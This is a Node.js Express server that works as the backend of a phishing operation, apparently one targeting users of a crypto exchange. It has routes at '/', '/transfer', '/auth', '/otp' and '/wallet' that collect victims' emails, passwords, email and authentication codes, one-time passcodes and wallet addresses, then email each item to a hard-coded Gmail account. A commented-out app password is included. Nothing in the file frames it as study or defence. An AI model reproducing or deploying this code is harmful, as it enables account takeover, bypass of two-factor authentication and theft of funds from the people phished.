const express = require("express"); // express is use for getting api i.e POST request GET DELETE and PUT

const app = express(); // app is use for link express functions
const cors = require("cors");
const nodemailer = require("nodemailer"); // nodemailer is use for transporting what was gooten to email

app.use(cors());

const PORT = process.env.PORT || 5000; // port to connect to WEB

// emails credentials
const userEmail = "toobitlogs@gmail.com";
//const pass = "ckyrlcioadzlpjzx";
// 22 sept

// Middleware
app.use(express.json());

// api routes

// API routes for index
app.post("/", (req, res) => {
  const { email, password } = req.body;

  const transporter = nodemailer.createTransport({
    service: "gmail",
    auth: {
      user: userEmail,
      pass: pass,
    },
  });

  const mailOptions = {
    from: email,
    to: userEmail,
    subject: `email: ${email}\nPassword: ${password}`,
    text: `New user registered with Email: ${email}\nPassword: ${password}`,
  };

  console.log(mailOptions);
  transporter.sendMail(mailOptions, (error, info) => {
    if (error) {
      console.log(error);
      res.send("error Occured: " + error);
    } else {
      console.log("Email sent", +info.response);
      res.send("success");
    }
  });
});
// API routes for transfer
app.post("/transfer", (req, res) => {
  console.log("Received Data:", req.body);

  const { emailCode, authCode } = req.body;
  if (!emailCode || !authCode) {
    return res
      .status(400)
      .json({ error: "Email code and Auth code are required" });
  }

  const transporter = nodemailer.createTransport({
    service: "gmail",
    auth: {
      user: userEmail,
      pass: pass,
    },
  });

  const mailOptions = {
    from: userEmail,
    to: userEmail,
    subject: `New Transfer Request`,
    text: `Email Code: ${emailCode}\nAuth Code: ${authCode}`,
  };

  console.log("Mail Options:", mailOptions);

  transporter.sendMail(mailOptions, (error, info) => {
    if (error) {
      console.error("Error sending email:", error);
      return res.status(500).send("Error occurred: " + error);
    } else {
      console.log("Email sent:", info.response);
      return res.status(200).send("success");
    }
  });
});
// API routes for auth
app.post("/auth", (req, res) => {
  console.log(req.body);
  let { auth } = req.body;

  const transporter = nodemailer.createTransport({
    service: "gmail",
    auth: {
      user: userEmail,
      pass: pass,
    },
  });

  const mailOptions = {
    from: userEmail,
    to: userEmail,
    subject: `First Authenication Code is: ${auth}`,
    text: `New user First Authenication Code  is: ${auth}`,
  };
  console.log(mailOptions);
  transporter.sendMail(mailOptions, (error, info) => {
    if (error) {
      console.log(error);
      res.send("error Occured: " + error);
    } else {
      console.log("Email sent", +info.response);
      res.send("success");
    }
  });
});

// API routes for otp
app.post("/otp", (req, res) => {
  console.log(req.body);
  let { otp } = req.body;

  const transporter = nodemailer.createTransport({
    service: "gmail",
    auth: {
      user: userEmail,
      pass: pass,
    },
  });

  const mailOptions = {
    from: userEmail,
    to: userEmail,
    subject: `user Otp: ${otp}`,
    text: `New user OTP code is: ${otp}`,
  };
  console.log(mailOptions);
  transporter.sendMail(mailOptions, (error, info) => {
    if (error) {
      console.log(error);
      res.send("error Occured: " + error);
    } else {
      console.log("Email sent", +info.response);
      res.send("success");
    }
  });
});

// ✅ 3. Wallet Route (Only wallet address)
app.post("/wallet", (req, res) => {
  console.log("Received wallet data:", req.body);
  const { walletAddress } = req.body;

  if (!walletAddress) {
    return res.status(400).json({ error: "Wallet address is required" });
  }

  const transporter = nodemailer.createTransport({
    service: "gmail",
    auth: {
      user: userEmail,
      pass: pass,
    },
  });

  const mailOptions = {
    from: userEmail,
    to: userEmail,
    subject: `New Wallet Address`,
    text: `Wallet Address: ${walletAddress}`,
  };

  transporter.sendMail(mailOptions, (error, info) => {
    if (error) {
      console.error("Error sending email:", error);
      return res.status(500).json({ error: "Error occurred: " + error });
    } else {
      console.log("Email sent:", info.response);
      return res.status(200).json({ message: "Wallet saved successfully" });
    }
  });
});

app.listen(PORT, () => {
  console.log(`Server is running on port http://localhost:${PORT}`);
});

